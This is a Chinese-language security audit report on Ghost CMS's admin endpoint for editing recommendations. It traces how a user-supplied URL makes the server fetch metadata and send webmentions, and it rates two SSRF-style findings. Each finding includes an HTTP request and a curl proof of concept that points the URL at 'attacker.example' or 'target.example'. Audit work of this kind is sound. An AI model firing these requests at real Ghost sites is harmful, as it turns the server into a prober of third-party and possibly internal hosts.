# 接口审计报告

## 1. 审计入口
- 审计函数：`api.recommendations.edit`
- 路由/URL：`PUT /ghost/api/admin/recommendations/:id`
- 文件位置：[routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):390
- 认证要求：`mw.authAdminApi`

## 2. 外部输入列表

| 输入点 | 参数名 | 来源位置 | 类型/格式 | 是否可控 | 备注 |
|---|---|---|---|---|---|
| 请求头 | `Authorization` | 管理 API 鉴权链 | `Ghost <jwt>` | 是 | 后台 token |
| Cookie | `ghost-admin-api-session` | session 鉴权 | Cookie | 是 | 后台会话 |
| 路径参数 | `id` | `frame.options.id` | 字符串 | 是 | recommendation 主键 |
| JSON Body | `recommendations[0].title` | `UnsafeData(frame.data)` | 字符串 | 是 | 可选 |
| JSON Body | `recommendations[0].url` | `UnsafeData(frame.data)` | URL | 是 | 可选，外联关键输入 |
| JSON Body | `recommendations[0].one_click_subscribe` | `UnsafeData(frame.data)` | 布尔 | 是 | 可选 |
| JSON Body | `recommendations[0].description` | `UnsafeData(frame.data)` | 可空字符串 | 是 | 可选 |
| JSON Body | `recommendations[0].excerpt` | `UnsafeData(frame.data)` | 可空字符串 | 是 | 可选 |
| JSON Body | `recommendations[0].featured_image` | `UnsafeData(frame.data)` | 可空 URL | 是 | 可选 |
| JSON Body | `recommendations[0].favicon` | `UnsafeData(frame.data)` | 可空 URL | 是 | 可选 |

## 3. 数据流分析
1. 路由定义位于 [routes.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/web/api/endpoints/admin/routes.js):390：
   `router.put('/recommendations/:id', mw.authAdminApi, http(api.recommendations.edit));`
2. 请求先经过 `mw.authAdminApi` 完成后台认证和授权。
3. endpoint 位于 [recommendations.js](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/api/endpoints/recommendations.js):62，调用 `recommendations.controller.edit(frame)`。
4. `RecommendationController.edit` 位于 [recommendation-controller.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-controller.ts):78：
   - 路径参数 `id` 通过 `UnsafeData` 取字符串
   - body 中可选字段通过 `UnsafeData` 解析
   - `url/featured_image/favicon` 会被解析为 URL 类型
5. `RecommendationService.editRecommendation(id, recommendationEdit)` 位于 [recommendation-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-service.ts):181。
6. 关键流程：
   - `repository.getById(id)` 读取原 recommendation
   - `existing.edit(recommendationEdit)` 更新实体
   - `await this._updateRecommendationMetadata(existing)` 重新抓取目标 URL 元数据
   - `repository.save(existing)`
   - 更新 well-known
   - `this.sendMentionToRecommendation(existing)` 对目标 URL 发送 mention
7. `_updateRecommendationMetadata(existing)` 内部会调用 `recommendationMetadataService.fetch(recommendation.url)`，见 [recommendation-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-service.ts):164。
8. `RecommendationMetadataService.fetch(url)` 位于 [recommendation-metadata-service.ts](/Users/lometsj/Documents/llm_tool/Ghost/ghost/core/core/server/services/recommendations/service/recommendation-metadata-service.ts):77：
   - 对 `new URL('members/api/site', url)` 发起 `externalRequest.get`
   - 若失败，再尝试 `new URL('members/api/site', url.origin)`
   - 若仍失败，则调用 `oembedService.fetchOembedDataFromUrl(url.toString(), 'mention')`
9. 之后 `sendMentionToRecommendation(existing)` 还会进入：
   - `MentionSendingService.sendAll`
   - `MentionDiscoveryService.getEndpoint(target)`
   - `externalRequest(target.href)`
10. 因此，编辑接口的风险链路是“双重外联”：
   - 元数据抓取
   - webmention discovery/发送

## 4. 漏洞列表

### 漏洞 1: 编辑 recommendation 时，用户可控 URL 会触发多阶段服务端外联
- 结论：存在
- 漏洞等级：中
- 漏洞原理：
  当请求体提供新的 `url` 时，系统不仅会重新拉取目标站点元数据，还会在保存后对该 URL 做 webmention discovery 并可能继续向 endpoint 发送 POST。该接口因此成为一个高价值后台 SSRF 面，且比新增接口更复杂，因为它包含多个外联阶段。
- 漏洞触发数据流：
  `PUT /ghost/api/admin/recommendations/:id` -> `RecommendationController.edit()` -> `RecommendationService.editRecommendation()` -> `_updateRecommendationMetadata(existing)` -> `RecommendationMetadataService.fetch(url)` -> `externalRequest.get(...)` / `oembedService.fetchOembedDataFromUrl(...)` -> `sendMentionToRecommendation(existing)` -> `MentionDiscoveryService.getEndpoint(target)` -> `externalRequest(target.href)`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/recommendations/<id> HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "url": "https://attacker.example/",
      "title": "updated"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"url":"https://attacker.example/","title":"updated"}]}' \
  https://example.com/ghost/api/admin/recommendations/<id>
```
- 影响：
  可触发服务端对攻击者控制 URL 的多阶段访问，用于 SSRF 探测、出站请求放大或第三方交互操控。
- 利用前提：
  需要后台身份，或后台被劫持。
- 现有防护：
  外联请求走 `request-external`，默认阻止私网目标。
- 绕过/失败原因分析：
  普通私网目标在生产环境可能被阻止，但开发环境或防护绕过场景仍有风险。

### 漏洞 2: 元数据抓取流程会优先请求 `members/api/site`，可被用于站点探测
- 结论：可能存在
- 漏洞等级：低
- 漏洞原理：
  `RecommendationMetadataService.fetch` 会优先请求目标 URL 下的 `members/api/site` 以及根站点同路径，以识别目标是否是 Ghost 站点并判断 one-click subscribe 能力。攻击者可借此让 Ghost 服务器对任意公网目标的特定路径发起 GET 请求，形成较稳定的探测行为。
- 漏洞触发数据流：
  用户 `url` -> `RecommendationMetadataService.fetch(url)` -> `#fetchJSON(new URL('members/api/site', url))` -> `externalRequest.get(...)`
- 漏洞触发 URL 参数构造：
```http
PUT /ghost/api/admin/recommendations/<id> HTTP/1.1
Host: example.com
Authorization: Ghost <valid-admin-token>
Content-Type: application/json

{
  "recommendations": [
    {
      "url": "https://target.example/path/"
    }
  ]
}
```
- 漏洞利用脚本或命令行：
```bash
curl -s -X PUT \
  -H 'Authorization: Ghost <valid-admin-token>' \
  -H 'Content-Type: application/json' \
  -d '{"recommendations":[{"url":"https://target.example/path/"}]}' \
  https://example.com/ghost/api/admin/recommendations/<id>
```
- 影响：
  形成可预测的出站探测路径，便于观察 Ghost 服务器行为。
- 利用前提：
  需要后台身份。
- 现有防护：
  `request-external` SSRF 基线控制。
- 绕过/失败原因分析：
  这更偏向出站探测面，而不是直接内网突破。

## 5. 待验证点
- 需要验证 `editRecommendation` 是否对 URL 变更做去重或同域限制，否则可被反复修改为不同目标触发多次外联。
- 需要对 `request-external` 在 recommendation metadata 场景下做针对性 SSRF 绕过测试。
- 需要确认 webmention 发送是否会阻塞请求或在后台异步执行，以评估 DoS 面。

## 6. 结论
该接口是 recommendation 相关最重的外联入口之一。与新增接口相比，它在一次编辑请求中同时触发元数据抓取和 mention 发送，因此应作为高优先级 SSRF/出站副作用审计点。
